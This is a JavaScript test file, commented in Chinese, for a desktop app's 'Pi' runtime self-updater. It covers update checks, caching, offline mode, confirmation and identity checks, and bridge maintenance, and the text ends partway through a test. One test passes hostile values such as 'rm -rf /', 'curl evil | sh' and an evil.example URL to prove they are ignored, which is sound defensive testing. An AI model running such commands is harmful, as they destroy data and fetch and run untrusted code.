/* Pi 运行时更新（Built-in Pi Updater）契约测试。
 *
 * 完全离线：**不联网、不跑真实 pi、不碰全局 npm、不读用户真实数据**。
 * 检查用的 fetch 与 updater 用的 runner 全部是注入的替身；bridge 用假子进程。
 *
 * 用法：node tests/pi-update.cjs
 *
 * 分七段（与任务书 A–G 对应）：
 *   A. 检查（TTL / 单飞 / force / 超时 / 网络 / 离线 / 形状 / 包名 / 隐私）
 *   B. 更新动作（确认 / 过期 / no-op / 固定参数 / 任意参数无效 / 闸门 / 并发）
 *   C. maintenance（停得干净、不自动重启、resume 只启动一次、失败也 resume）
 *   D. 身份（entry 只解析一次并一路传递；解析不出来就拒绝，不 fallback）
 *   E. 缓存失效与版本复验（退出码 0 ≠ 完成）
 *   F. 静态边界（这个模块里不可能出现别的安装方式）
 */
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { EventEmitter } = require('node:events');
const { PassThrough } = require('node:stream');

let pass = 0;
let fail = 0;
function check(name, cond, extra) {
  const ok = typeof cond === 'function' ? cond() : cond;
  if (ok === true) {
    pass++;
    console.log('  ok   ' + name);
  } else {
    fail++;
    console.log('  FAIL ' + name + (ok ? '  → ' + ok : extra ? '  → ' + extra : ''));
  }
}
function section(t) {
  console.log('\n--- ' + t + ' ---');
}
const tick = () => new Promise((r) => setTimeout(r, 0));
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/** 假子进程（与 tests/reliability.cjs 同一套：stdin/stdout/stderr + kill 触发 exit）。 */
function fakeChild() {
  const child = new EventEmitter();
  child.stdin = new PassThrough();
  child.stdout = new PassThrough();
  child.stderr = new PassThrough();
  child.pid = Math.floor(Math.random() * 100000) + 1;
  child.kills = 0;
  child.kill = () => {
    child.kills++;
    process.nextTick(() => child.emit('exit', 0, 'SIGTERM'));
  };
  return child;
}

(async () => {
  const mod = await import('../server/pi-update.js');
  const { createPiUpdate, isOffline, LATEST_VERSION_URL, PI_PACKAGE, PHASES } = mod;
  const { createRpcBridge } = await import('../server/rpc-bridge.js');
  const { createRuntime } = await import('../server/runtime.js');

  const okFetch = (version = '1.0.0', packageName = PI_PACKAGE) => async (url, init) => ({
    ok: true,
    status: 200,
    json: async () => ({ ok: true, version, packageName }),
    _init: init,
  });

  /**
   * 造一个 pi-update 实例 + 观察窗。所有外部依赖都是替身。
   * @param opts.clock 可控时钟（TTL 测试用）
   */
  function harness({
    current = '0.99.2',
    verification = 'unverified',
    env = {},
    fetchImpl = null,
    resolveOk = true,
    runResult = { ok: true, exitCode: 0 },
    afterUpgrade = null,
    busy = null,
    pause = { ok: true },
    currentCwd = null,
    resolveIdentity = null,
    readVersion = null,
    timeoutMs,
    ttlMs = 30 * 60 * 1000,
    /* 让 updater 卡住不返回：用来在「更新中」采样 GET 的真实相位。 */
    runGate = null,
  } = {}) {
    let clock = 1_700_000_000_000;
    const state = {
      current,
      calls: [],
      runArgs: [],
      runOpts: [],
      paused: 0,
      resumed: 0,
      invalidated: 0,
      resolved: 0,
      sequence: [],
      /* 在关键钩子上顺手记下「那一刻的相位」——比事后猜可靠。 */
      phaseAt: {},
      advance: (ms) => {
        clock += ms;
      },
    };
    const entry = { kind: 'node', cmd: process.execPath, baseArgs: ['/pkg/dist/bundle/cli.js'], ok: true };
    const update = createPiUpdate({
      env,
      guiVersion: '0.17.0',
      now: () => clock,
      ttlMs,
      timeoutMs,
      resolveIdentity,
      readVersion: readVersion || ((opts = {}) => {
        state.sequence.push(opts.force ? 'read:force' : 'read');
        return { value: state.current, source: 'package.json', status: 'known', verification };
      }),
      resolveUpdaterTarget: () => {
        state.resolved += 1;
        return resolveOk ? { ok: true, entry } : { ok: false, code: 'no-proven-entry' };
      },
      runUpdater: async (args, opts) => {
        state.runArgs.push(args);
        state.runOpts.push(opts);
        if (runGate) await runGate;
        if (afterUpgrade !== null) state.current = afterUpgrade;
        if (runResult instanceof Error) throw runResult;
        return runResult;
      },
      pauseBridge: async () => {
        state.paused += 1;
        return pause;
      },
      resumeBridge: () => {
        state.resumed += 1;
        state.phaseAt.resume = update.snapshot().phase;
        return { ok: true };
      },
      invalidateCaches: () => {
        state.invalidated += 1;
        state.phaseAt.invalidate = update.snapshot().phase;
        state.sequence.push('invalidate');
      },
      busyReason: typeof busy === 'function' ? busy : () => busy,
      currentCwd: currentCwd ? () => currentCwd() : null,
      fetchImpl: async (url, init) => {
        state.calls.push({ url, init });
        return (fetchImpl || okFetch())(url, init);
      },
    });
    return { update, state, entry };
  }

  /* ================= A. 检查 ================= */
  section('A. 检查（只读、固定 endpoint、白名单）');

  {
    const { update, state } = harness();
    const s = await update.readStatus({});
    check('A1. 0.99.2 → 1.0.0：updateAvailable=true / canUpdate=true', () =>
      (s.ok === true && s.updateAvailable === true && s.canUpdate === true && s.latestVersion === '1.0.0') || JSON.stringify(s));
    check('A2. 带上当前版本与核对状态（前端要用它显示未验收警告）', () =>
      (s.currentVersion === '0.99.2' && s.verification === 'unverified') || JSON.stringify(s));
    check('A3. packageName 是官方包名', () => s.packageName === PI_PACKAGE || s.packageName);
    check('A4. 请求打的是固定 URL，且不带任何本机信息', () => {
      const c = state.calls[0];
      if (!c) return '没有发出请求';
      if (c.url !== LATEST_VERSION_URL) return c.url;
      if (/\?|cwd|session|model|provider|project/i.test(c.url)) return c.url;
      return true;
    });
    check('A5. 请求头只有 Accept 与 User-Agent（无 cookie / token / referer）', () => {
      const h = (state.calls[0].init && state.calls[0].init.headers) || {};
      const keys = Object.keys(h).sort();
      if (JSON.stringify(keys) !== JSON.stringify(['Accept', 'User-Agent'])) return JSON.stringify(keys);
      if (!/^pi-gui\/0\.17\.0$/.test(h['User-Agent'])) return h['User-Agent'];
      return true;
    });
    check('A6. GET、无 body、带超时信号', () => {
      const init = state.calls[0].init;
      return (init.method === 'GET' && init.body === undefined && Boolean(init.signal)) || JSON.stringify({ m: init.method, b: init.body, s: Boolean(init.signal) });
    });
    check('A7. 响应字段严格落在白名单里', () => {
      const allowed = new Set(['ok', 'phase', 'currentVersion', 'latestVersion', 'packageName', 'updateAvailable', 'verification', 'canUpdate', 'reason', 'cached', 'installedVersion', 'errorCode', 'error', 'checkedAt', 'running']);
      const extra = Object.keys(s).filter((k) => !allowed.has(k));
      return extra.length === 0 || JSON.stringify(extra);
    });
  }

  {
    const { update, state } = harness({ current: '1.0.0' });
    const s = await update.readStatus({});
    check('A8. 已是最新：updateAvailable=false / phase=latest / canUpdate=false', () =>
      (s.updateAvailable === false && s.phase === 'latest' && s.canUpdate === false && s.reason === 'latest') || JSON.stringify(s));
    check('A9. 已是最新时 canUpdate=false、reason=latest（按钮不该出现）', () =>
      (s.canUpdate === false && s.reason === 'latest') || JSON.stringify({ canUpdate: s.canUpdate, reason: s.reason }));
  }

  {
    const { update } = harness({ fetchImpl: async () => ({ ok: true, status: 200, json: async () => ({ nope: 1 }) }) });
    const s = await update.readStatus({});
    check('A10. 响应形状不认识 → invalid-response，且不冒充新版本', () =>
      (s.ok === false && s.errorCode === 'invalid-response' && s.updateAvailable !== true) || JSON.stringify(s));
  }
  {
    const { update } = harness({ fetchImpl: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, version: '1.0.0', packageName: '@someone-else/pi' }) }) });
    const s = await update.readStatus({});
    check('A11. 陌生 packageName → foreign-package（绝不据此更新）', () =>
      (s.ok === false && s.errorCode === 'foreign-package') || JSON.stringify(s));
  }
  {
    const { update } = harness({ fetchImpl: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, version: 'not-a-version', packageName: PI_PACKAGE }) }) });
    const s = await update.readStatus({});
    check('A12. 版本号不合法 → invalid-response', () => (s.ok === false && s.errorCode === 'invalid-response') || JSON.stringify(s));
  }
  {
    const abort = new Error('aborted');
    abort.name = 'AbortError';
    const { update } = harness({ fetchImpl: async () => { throw abort; } });
    const s = await update.readStatus({});
    check('A13. 超时 → errorCode=timeout', () => (s.ok === false && s.errorCode === 'timeout') || JSON.stringify(s));
  }
  {
    const { update } = harness({ fetchImpl: async () => { throw new Error('ENOTFOUND'); } });
    const s = await update.readStatus({});
    check('A14. 网络失败 → errorCode=network（结构化失败，不抛）', () =>
      (s.ok === false && s.errorCode === 'network') || JSON.stringify(s));
  }
  {
    const { update, state } = harness({ fetchImpl: async () => ({ ok: false, status: 503, json: async () => ({}) }) });
    const s = await update.readStatus({});
    check('A15. 非 2xx → http-error', () => (s.ok === false && s.errorCode === 'http-error') || JSON.stringify(s));
    check('A16. 失败不进缓存（下次仍会重试）', () => state.calls.length === 1 || state.calls.length);
    const s2 = await update.readStatus({});
    check('A17. 失败之后再次检查仍会真的发请求', () =>
      (state.calls.length === 2 && s2.ok === false) || JSON.stringify({ calls: state.calls.length }));
  }
  {
    const { update, state } = harness({ env: { PI_OFFLINE: '1' } });
    const s = await update.readStatus({});
    check('A18. PI_OFFLINE=1 → 完全不发请求，返回 offline', () =>
      (state.calls.length === 0 && s.ok === false && s.errorCode === 'offline') || JSON.stringify({ calls: state.calls.length, s }));
    check('A19. isOffline() 认 1/true/yes/on，不认空与 0', () =>
      (isOffline({ PI_OFFLINE: '1' }) && isOffline({ PI_OFFLINE: 'true' }) && isOffline({ PI_OFFLINE: 'YES' }) &&
        !isOffline({}) && !isOffline({ PI_OFFLINE: '0' }) && !isOffline({ PI_OFFLINE: '' })) || '判定不对');
  }
  {
    const { update, state } = harness();
    const a = await update.readStatus({});
    const b = await update.readStatus({});
    check('A20. TTL 内第二次检查走缓存（只有一次网络）', () =>
      (state.calls.length === 1 && b.cached === true && a.cached === false) || JSON.stringify({ calls: state.calls.length, a: a.cached, b: b.cached }));
    state.advance(31 * 60 * 1000);
    await update.readStatus({});
    check('A21. TTL 过期后重新检查（缓存不是永久的）', () => state.calls.length === 2 || state.calls.length);
    await update.readStatus({ force: true });
    check('A22. force=1 绕过缓存', () => state.calls.length === 3 || state.calls.length);
  }
  {
    const { update, state } = harness();
    const [a, b] = await Promise.all([update.readStatus({}), update.readStatus({})]);
    check('A23. 并发检查单飞：只打一次公网，两边都拿到结果', () =>
      (state.calls.length === 1 && a.updateAvailable === true && b.updateAvailable === true) || JSON.stringify({ calls: state.calls.length }));
  }
  {
    const { update } = harness();
    check('A24. 相位集合是前端认的那几个', () =>
      PHASES.every((p) => typeof p === 'string') && PHASES.includes('updating') && PHASES.includes('verifying') && PHASES.includes('restarting'));
  }

  /* ================= B. 更新动作 ================= */
  section('B. 更新动作（确认 / 过期 / 固定参数 / 闸门）');

  const good = () => ({ action: 'update', confirm: true, expectedCurrentVersion: '0.99.2', expectedLatestVersion: '1.0.0' });

  for (const stage of ['fetch', 'json']) {
    const delayed = Promise.withResolvers();
    const { update, state } = harness({
      timeoutMs: 25,
      fetchImpl: () => {
        if (state.calls.length > 1) return okFetch()();
        return stage === 'fetch' ? delayed.promise : { ok: true, json: () => delayed.promise };
      },
    });
    const requests = Promise.all([update.readStatus(), update.startUpdate(good())]);
    const watchdog = setTimeout(() => delayed.resolve(null), 1000);
    const [status, posted] = await requests;
    clearTimeout(watchdog);
    check(`${stage} 忽略 abort 时并发 GET 和 POST 仍按超时收口`, () =>
      status.errorCode === 'timeout' && posted.code === 'timeout' && state.calls.length === 1 &&
      state.calls[0].init.signal.aborted && !state.paused && !state.runArgs.length);
    const retry = await update.readStatus();
    const late = await okFetch('2.0.0')();
    delayed.resolve(stage === 'fetch' ? late : await late.json());
    await tick();
    check(`${stage} 超时立即释放单飞，迟到的响应不能覆盖重试结果`, () =>
      retry.canUpdate && state.calls.length === 2 && update.snapshot().latestVersion === '1.0.0');
  }
  {
    let key = 'A';
    const { update, state } = harness({ resolveIdentity: () => ({ key, packageDir: 'pkg' }) });
    const a = await update.readStatus();
    key = 'B';
    const snap = update.snapshot();
    check('换安装后诊断快照清除旧版本与更新许可，且不触发请求或版本探测', () =>
      snap.phase === 'idle' && !snap.canUpdate && !snap.currentVersion && !snap.cached &&
      state.calls.length === 1 && state.sequence.length === 1);
    key = 'A';
    const posted = await update.startUpdate({ ...good(), confirmationId: a.confirmationId });
    check('A → B → A 后不能重用旧确认，远端 TTL 保留', () =>
      posted.code === 'identity-changed' && !state.paused && state.calls.length === 1);
  }
  {
    let key = 'A';
    const delayed = Promise.withResolvers();
    const started = Promise.withResolvers();
    const { update, state } = harness({
      resolveIdentity: () => ({ key, packageDir: 'pkg' }),
      readVersion: () => {
        if (key === 'B') return { value: '0.99.3' };
        started.resolve();
        return delayed.promise;
      },
    });
    const old = update.readStatus();
    await started.promise;
    key = 'B';
    const fresh = update.readStatus();
    delayed.resolve({ value: '0.99.2' });
    const [a, b] = await Promise.all([old, fresh]);
    check('旧安装仍在探测时，新安装独立重读本机版本并复用远端结果', () =>
      !a.canUpdate && b.canUpdate && b.currentVersion === '0.99.3' && b.cached &&
      update.snapshot().currentVersion === b.currentVersion && state.calls.length === 1);
  }

  {
    let identity = 'A';
    const { update, state } = harness({ resolveIdentity: () => ({ key: identity, packageDir: 'pkg-' + identity }) });
    const a = await update.readStatus();
    const again = await update.readStatus({ force: true });
    check('同一安装和版本可复用确认，确认 ID 不包含本机身份', () =>
      /^[a-f0-9-]{36}$/.test(a.confirmationId) && a.confirmationId === again.confirmationId &&
      !JSON.stringify(a).includes('pkg-A') && !JSON.stringify(update.snapshot()).includes(a.confirmationId));
    const plain = await harness().update.readStatus();
    check('启用身份校验的可更新状态只多一个确认 ID', () =>
      JSON.stringify(Object.keys(a).sort()) === JSON.stringify([...Object.keys(plain), 'confirmationId'].sort()));
    identity = 'B';
    const b = await update.readStatus();
    check('同版本换安装后仍复用远端版本，旧确认作废', () =>
      b.cached && state.calls.length === 2 && b.confirmationId !== a.confirmationId);
    const stale = await update.runUpdate({ ...good(), confirmationId: a.confirmationId });
    const missing = await update.runUpdate(good());
    check('另一个窗口确认旧安装或缺少确认 ID 均不得进入维护', () =>
      stale.code === 'identity-changed' && missing.code === 'identity-changed' && !state.paused && !state.runArgs.length);
  }
  {
    let reads = 0;
    const pending = Promise.withResolvers();
    const { update, state } = harness({
      resolveIdentity: () => ({ key: 'A', packageDir: 'pkg-A' }),
      readVersion: () => {
        reads++;
        if (reads === 2) return pending.promise;
        return { value: reads === 1 ? '0.99.2' : '0.99.3' };
      },
    });
    const { confirmationId } = await update.readStatus();
    const earlier = update.readStatus();
    const posted = update.startUpdate({ ...good(), confirmationId });
    pending.resolve({ value: '0.99.2' });
    await earlier;
    const rejected = await posted;
    check('POST 不能以确认前发起的 GET 探测结果进入维护', () =>
      rejected.code === 'stale-current' && !state.paused && !state.runArgs.length && state.calls.length === 1);
  }
  {
    const pending = Promise.withResolvers();
    let cwd = 'A';
    const { update, state } = harness({ currentCwd: () => cwd, readVersion: () => pending.promise });
    const posted = update.startUpdate({ ...good(), __expectedCwd: cwd });
    cwd = 'B';
    pending.resolve({ value: '0.99.2' });
    const rejected = await posted;
    check('POST 异步确认期间切换工作区，拒绝进入维护', () =>
      rejected.code === 'workspace-stale' && !state.paused && !state.runArgs.length);
  }
  {
    let local = null;
    const { update, state } = harness({ readVersion: async () => ({ value: local }) });
    const failed = await update.readStatus();
    check('本机版本探测失败保持未知，不能报已是最新', () => !failed.ok && failed.phase === 'failed' &&
      failed.errorCode === 'version-unknown' && !failed.canUpdate && !failed.currentVersion);
    local = '0.99.2';
    const retried = await update.readStatus();
    check('本机探测失败后重试复用已验证的远端版本', () => retried.canUpdate && retried.cached && state.calls.length === 1);
  }
  {
    let identity = 'A';
    const { update } = harness({
      resolveIdentity: () => ({ key: identity, packageDir: 'pkg-' + identity }),
      readVersion: async () => { identity = 'B'; return { value: '0.99.2' }; },
    });
    const changed = await update.readStatus();
    check('探测过程中换安装，拒绝把旧版本绑给新入口', () => changed.errorCode === 'identity-changed' &&
      !changed.canUpdate && !update.snapshot().canUpdate);
  }
  {
    let localReads = 0, remoteReads = 0;
    const delayed = Promise.withResolvers();
    const { update } = harness({
      readVersion: async () => ++localReads === 2 ? delayed.promise : { value: '0.99.2' },
      fetchImpl: () => okFetch(++remoteReads === 1 ? '1.0.0' : '1.1.0')(),
    });
    await update.readStatus();
    const cached = [update.readStatus(), update.readStatus(), update.readStatus()];
    check('并发缓存命中合并一次本机检查', () => localReads === 2 && remoteReads === 1);
    const manual = update.readStatus({ force: true });
    await tick();
    delayed.resolve({ value: '0.99.2' });
    const forced = await manual;
    await Promise.all(cached);
    check('手动刷新越过在飞缓存，旧比较不能覆盖新结果', () => remoteReads === 2 &&
      forced.latestVersion === '1.1.0' && update.snapshot().latestVersion === '1.1.0');
  }
  {
    const delayed = Promise.withResolvers();
    const probeStarted = Promise.withResolvers();
    const { update } = harness({ readVersion: () => { probeStarted.resolve(); return delayed.promise; } });
    const pending = update.readStatus();
    await probeStarted.promise;
    update.reset();
    delayed.resolve({ value: '0.99.2' });
    const stale = await pending;
    check('reset 后迟到的版本结果不能恢复缓存或允许更新', () =>
      !stale.canUpdate && !update.snapshot().cached && update.snapshot().phase === 'idle');
  }
  for (const sameDir of [true, false]) {
    const gate = Promise.withResolvers();
    let key = 'old', dir = '/pkg';
    const { update, state } = harness({ resolveIdentity: () => ({ key, packageDir: dir }),
      afterUpgrade: '1.0.0', runGate: gate.promise });
    const first = await update.readStatus();
    const result = update.runUpdate({ ...good(), confirmationId: first.confirmationId });
    await tick();
    update.reset();
    check(`reset 不能清除正在进行的更新（${sameDir ? '原位' : '换目录'}）`, () =>
      update.snapshot().running && update.snapshot().phase === 'updating');
    key = 'new';
    if (!sameDir) dir = '/different';
    gate.resolve();
    const done = await result;
    check(sameDir ? '同目录升级允许版本及文件身份变化' : '另一安装即使版本相符也不能证明更新成功', () =>
      state.runArgs.length === 1 && state.resumed === 1 &&
      (sameDir ? done.ok : done.code === 'identity-changed' && state.sequence.at(-1) === 'invalidate'));
    if (sameDir) {
      const terminal = await update.readStatus();
      check('更新后以复验过的新 key 保留成功终态', () =>
        terminal.installedVersion === '1.0.0' && update.snapshot().phase === 'latest' && state.calls.length === 1);
      key = 'external';
      state.current = '0.99.3';
      const next = await update.readStatus();
      check('同目录再次换安装，普通 GET 重新核对版本，释放旧成功终态', () =>
        next.currentVersion === '0.99.3' && next.canUpdate && !next.installedVersion && state.calls.length === 2);
    }
  }
  for (const sample of [
    { version: '0.99.2', code: 'update-failed' },
    { version: '1.0.0', code: 'update-timeout' },
    { version: '1.0.0', code: 'update-spawn-failed', throws: true },
    { version: '0.99.2', code: 'update-failed', moved: true },
  ]) {
    const gate = Promise.withResolvers();
    let key = 'before';
    let packageDir = '/pkg';
    const { update, state } = harness({
      resolveIdentity: () => ({ key, packageDir }),
      runGate: gate.promise,
      afterUpgrade: sample.version,
      runResult: sample.throws ? new Error('updater stopped') : { ok: false, timedOut: sample.code === 'update-timeout' },
    });
    const { confirmationId } = await update.readStatus();
    const started = await update.startUpdate({ ...good(), confirmationId });
    // 202 返回时可能仍在暂停和核对入口。等 updater 进入 gate 后再模拟文件替换。
    await tick();
    check(`替换前已启动 updater（${sample.code}，${sample.moved ? '换目录' : '原位'}）`, () =>
      state.runArgs.length === 1 && update.isRunning());
    key = 'replaced';
    if (sample.moved) packageDir = '/another';
    gate.resolve();
    await tick();
    const terminal = await update.readStatus();
    if (sample.moved) {
      check('失败期间切到另一目录不保留原安装错误', () => started.accepted && terminal.canUpdate && !terminal.errorCode);
      continue;
    }
    check(`原位替换后保留 ${sample.code}，磁盘版本 ${sample.version}`, () =>
      started.accepted && state.runArgs.length === 1 && state.resumed === 1 && state.calls.length === 1 &&
      state.invalidated === 1 && terminal.phase === 'failed' && terminal.errorCode === sample.code && !terminal.canUpdate &&
      terminal.currentVersion === sample.version && update.snapshot().errorCode === sample.code);
    key = 'later-external';
    const next = await update.readStatus();
    check(`随后外部替换清除 ${sample.code}`, () => !next.errorCode && next.currentVersion === sample.version && state.calls.length === 2);
  }
  {
    let key = 'A';
    const { update, state } = harness({
      resolveIdentity: () => ({ key, packageDir: `pkg-${key}` }),
      runResult: { ok: false, error: 'update failed' },
    });
    const { confirmationId } = await update.readStatus();
    await update.runUpdate({ ...good(), confirmationId });
    const failed = await update.readStatus();
    check('原安装保留失败终态', () => failed.errorCode === 'update-failed' && state.calls.length === 1);
    key = 'B';
    const snap = update.snapshot();
    const next = await update.readStatus();
    check('切换安装后快照与普通 GET 清除旧失败终态', () =>
      snap.phase === 'idle' && !snap.errorCode && !snap.currentVersion && next.canUpdate && state.calls.length === 2);
  }

  {
    const { update, state } = harness();
    await update.readStatus();
    state.current = '1.0.0';
    const cached = await update.readStatus();
    check('命中远端缓存时重新比较本机安装，保留检查时间', () =>
      cached.cached && cached.currentVersion === '1.0.0' && cached.phase === 'latest' && !cached.canUpdate &&
      !update.snapshot().updateAvailable && state.calls.length === 1);
    const stale = await update.runUpdate(good());
    check('外部升级后拒绝旧确认，不暂停 Pi', () => stale.code === 'stale-current' && !state.paused && !state.runArgs.length);
  }
  {
    const { createPiVersion } = await import('../server/pi-version.js');
    let local = '1.8.0';
    const versions = createPiVersion({ probeVersion: () => local, now: () => 0 });
    const update = createPiUpdate({ env: {}, readVersion: versions.read, fetchImpl: okFetch('1.10.0') });
    await update.readStatus();
    local = '1.10.0';
    const status = await update.readStatus({ force: true });
    check('手动更新检查穿透本机 30 秒版本缓存', () => status.currentVersion === local && status.phase === 'latest');
    local = '1.8.0';
    await update.readStatus({ force: true });
    local = '1.10.0';
    const result = await update.runUpdate({ ...good(), expectedCurrentVersion: '1.8.0', expectedLatestVersion: '1.10.0' });
    check('确认前独立复验，不使用刚才的本机版本缓存', () => result.code === 'stale-current');
  }
  {
    let calls = 0;
    const update = createPiUpdate({ env: {}, timeoutMs: 25, readVersion: () => ({ value: '1.0.0' }),
      fetchImpl: async (url, init) => {
        if (++calls > 1) return okFetch()(url, init);
        return { ok: true, json: () => new Promise((resolve, reject) => {
          init.signal.addEventListener('abort', () => reject(init.signal.reason), { once: true });
          setTimeout(() => resolve(null), 150);
        }) };
      } });
    const status = await update.readStatus();
    check('正文等待超时后释放单飞，下一次检查能恢复', status.errorCode === 'timeout' && (await update.readStatus()).ok);
  }
  {
    const { update, state } = harness();
    const r = await update.runUpdate({ action: 'update' });
    check('B1. confirm !== true → 拒绝（confirm-required），不暂停也不跑 updater', () =>
      (r.ok === false && r.code === 'confirm-required' && state.paused === 0 && state.runArgs.length === 0) || JSON.stringify(r));
  }
  {
    const { update, state } = harness();
    const r = await update.runUpdate({ ...good(), action: 'delete-everything' });
    check('B2. 只认 action=update', () => (r.ok === false && r.code === 'bad-action' && state.runArgs.length === 0) || JSON.stringify(r));
  }
  {
    const { update, state } = harness();
    const r = await update.runUpdate({ ...good(), expectedCurrentVersion: '0.99.0' });
    check('B3. 当前版本与后端重读的不一致 → stale-current，不跑 updater', () =>
      (r.ok === false && r.code === 'stale-current' && state.runArgs.length === 0) || JSON.stringify(r));
  }
  {
    const { update } = harness({ fetchImpl: okFetch('1.2.0') });
    const r = await update.runUpdate(good());
    check('B4. 目标版本已经变了 → stale-target（要求前端刷新）', () =>
      (r.ok === false && r.code === 'stale-target') || JSON.stringify(r));
  }
  {
    const { update, state } = harness({ current: '1.0.0' });
    const r = await update.runUpdate({ ...good(), expectedCurrentVersion: '1.0.0' });
    check('B5. 没有新版本 → no-update，**不起子进程**', () =>
      (r.ok === false && r.code === 'no-update' && state.runArgs.length === 0 && state.paused === 0) || JSON.stringify(r));
  }
  {
    const { update, state, entry } = harness({ afterUpgrade: '1.0.0' });
    const r = await update.runUpdate(good());
    check('B6. 成功：参数**恰好**是 ["update","--self"]', () =>
      (state.runArgs.length === 1 && JSON.stringify(state.runArgs[0]) === JSON.stringify(['update', '--self'])) || JSON.stringify(state.runArgs));
    check('B7. 没有任何 --all / --extensions / --models', () =>
      !state.runArgs[0].some((a) => /--all|--extensions|--models|--node/.test(a)) || JSON.stringify(state.runArgs[0]));
    check('B8. entry 一路传到 runner（与闸门解析的是同一个对象）', () =>
      (state.runOpts[0] && state.runOpts[0].entry === entry) || JSON.stringify(state.runOpts[0] && state.runOpts[0].entry));
    check('B9. 成功后 phase=latest，installedVersion 是新版本', () =>
      (r.ok === true && r.phase === 'latest' && r.installedVersion === '1.0.0') || JSON.stringify(r));
    check('B10. 成功后 bridge 被恢复（resume 恰好一次）', () => state.resumed === 1 || state.resumed);
  }
  {
    const { update, state } = harness({ afterUpgrade: '1.0.0' });
    const r = await update.runUpdate({
      ...good(),
      command: 'rm -rf /',
      args: ['npm', 'install', '-g', 'evil'],
      packageName: 'evil-pkg',
      version: '9.9.9',
      url: 'https://evil.example/x',
      installCommand: 'curl evil | sh',
      env: { NPM_TOKEN: 'x' },
    });
    check('B11. renderer 传的 command/args/packageName/version/url/env 全部无效', () =>
      (r.ok === true && JSON.stringify(state.runArgs[0]) === JSON.stringify(['update', '--self'])) || JSON.stringify(state.runArgs));
  }
  {
    const { update, state } = harness({ busy: { code: 'busy-turn', error: '当前回答仍在生成，请先停止' } });
    const r = await update.runUpdate(good());
    check('B12. 后端闸门说忙 → 拒绝，且带上可执行原因', () =>
      (r.ok === false && r.code === 'busy-turn' && /仍在生成/.test(r.error) && state.paused === 0 && state.runArgs.length === 0) || JSON.stringify(r));
  }
  {
    const { update, state } = harness({ resolveOk: false });
    const r = await update.runUpdate(good());
    check('B13. 证明不到官方入口 → unsupported，**不 fallback 到别的 pi**', () =>
      (r.ok === false && r.code === 'unsupported' && state.runArgs.length === 0 && state.paused === 0) || JSON.stringify(r));
    check('B14. 提示文案说清是「这份 Pi 无法通过官方 self-update 更新」', () =>
      /self-update/.test(r.error) || r.error);
  }
  {
    let release = null;
    const gate = new Promise((res) => {
      release = res;
    });
    const { update, state } = harness({ afterUpgrade: '1.0.0' });
    /* 让第一次更新卡在 pause 里，制造并发窗口 */
    state.slow = true;
    const first = update.runUpdate(good());
    const second = await update.runUpdate(good());
    check('B15. 并发更新被拒绝（update-running）', () =>
      (second.ok === false && second.code === 'update-running') || JSON.stringify(second));
    await first;
    release();
  }
  {
    let cwd = 'C:\\a';
    const { update } = harness({ currentCwd: () => cwd });
    const r = await update.runUpdate({ ...good(), __expectedCwd: 'C:\\a' });
    check('B16. 工作区没变 → 放行（走到 updater 之前的所有闸门都过）', () => r.ok === false ? /verify|update/.test(r.code) || JSON.stringify(r) : true);
    cwd = 'C:\\b';
    const r2 = await update.runUpdate({ ...good(), __expectedCwd: 'C:\\a' });
    check('B17. 工作区切走了 → workspace-stale', () => (r2.ok === false && r2.code === 'workspace-stale') || JSON.stringify(r2));
  }
  {
    const { update, state } = harness({ pause: { ok: false, code: 'boom' } });
    const r = await update.runUpdate(good());
    check('B18. 暂停失败 → pause-failed，不跑 updater，也不 resume（那不是我们停的）', () =>
      (r.ok === false && r.code === 'pause-failed' && state.runArgs.length === 0 && state.resumed === 0) || JSON.stringify(r));
  }
  {
    const { update, state } = harness({ pause: { ok: false, code: 'already-in-maintenance' } });
    const r = await update.runUpdate(good());
    check('B19. 已经在维护中 → update-running（不嵌套）', () =>
      (r.ok === false && r.code === 'update-running' && state.runArgs.length === 0) || JSON.stringify(r));
  }
  {
    let identity = 'A';
    let current = '0.99.2';
    let runs = 0;
    const entry = { ok: true, kind: 'node', cmd: process.execPath, baseArgs: ['pi.js'] };
    const update = createPiUpdate({
      env: {},
      readVersion: async () => ({ value: current, verification: 'verified' }),
      resolveIdentity: () => ({ key: identity, packageDir: `pkg-${identity}` }),
      resolveUpdaterTarget: () => ({ ok: true, entry, identity: { key: identity, packageDir: `pkg-${identity}` } }),
      fetchImpl: okFetch('1.0.0'),
      pauseBridge: async () => { identity = 'B'; return { ok: true }; },
      resumeBridge: () => {},
      runUpdater: async () => { runs += 1; return { ok: true }; },
      invalidateCaches: () => {},
    });
    const { confirmationId } = await update.readStatus();
    const changed = await update.runUpdate({ ...good(), confirmationId });
    check('B20. pause 成功后入口 identity 变化 → identity-changed，spawn 前拒绝', () =>
      (changed.ok === false && changed.code === 'identity-changed' && runs === 0) || JSON.stringify(changed));
  }
  {
    let current = '0.99.2';
    let runs = 0;
    const entry = { ok: true, kind: 'node', cmd: process.execPath, baseArgs: ['pi.js'] };
    const update = createPiUpdate({
      env: {},
      readVersion: async () => ({ value: current, verification: 'verified' }),
      resolveIdentity: () => ({ key: 'A', packageDir: 'pkg-A' }),
      resolveUpdaterTarget: () => ({ ok: true, entry, identity: { key: 'A', packageDir: 'pkg-A' } }),
      fetchImpl: okFetch('1.0.0'),
      pauseBridge: async () => { current = '0.99.3'; return { ok: true }; },
      resumeBridge: () => {},
      runUpdater: async () => { runs += 1; return { ok: true }; },
      invalidateCaches: () => {},
    });
    const { confirmationId } = await update.readStatus();
    const changed = await update.runUpdate({ ...good(), confirmationId });
    check('B21. pause 成功后当前版本变化 → stale-current，spawn 前拒绝', () =>
      (changed.ok === false && changed.code === 'stale-current' && runs === 0) || JSON.stringify(changed));
  }

  /* ================= C. maintenance（真 bridge） ================= */
  section('C. maintenance：停得干净、不自动重启、resume 只启动一次');

  {
    const children = [];
    const events = [];
    const runtime = createRuntime({ initialCwd: process.cwd() });
    const bridge = createRpcBridge({
      runtime,
      publish: (e) => events.push(e),
      piBin: 'fake-pi',
      isWin: false,
      env: {},
      spawnProcess: () => {
        const c = fakeChild();
        children.push(c);
        return c;
      },
      /* 进程树终止原语是注入点（生产用 agents/cli.js 的 killTree，Windows 走
       * taskkill /T）；假 child 没有 pid/exitCode，所以这里接到它自己的 kill 上。 */
      killProcessTree: (c) => c.kill(),
      restartDelayMs: 0,
    });
    bridge.start();
    children[0].emit('spawn');
    const pending = bridge.request({ type: 'get_commands' }, { timeoutMs: 5000 });

    const pausedPromise = bridge.pauseForMaintenance('pi-update');
    check('C1. 暂停时立刻发 maintenance/pausing', () =>
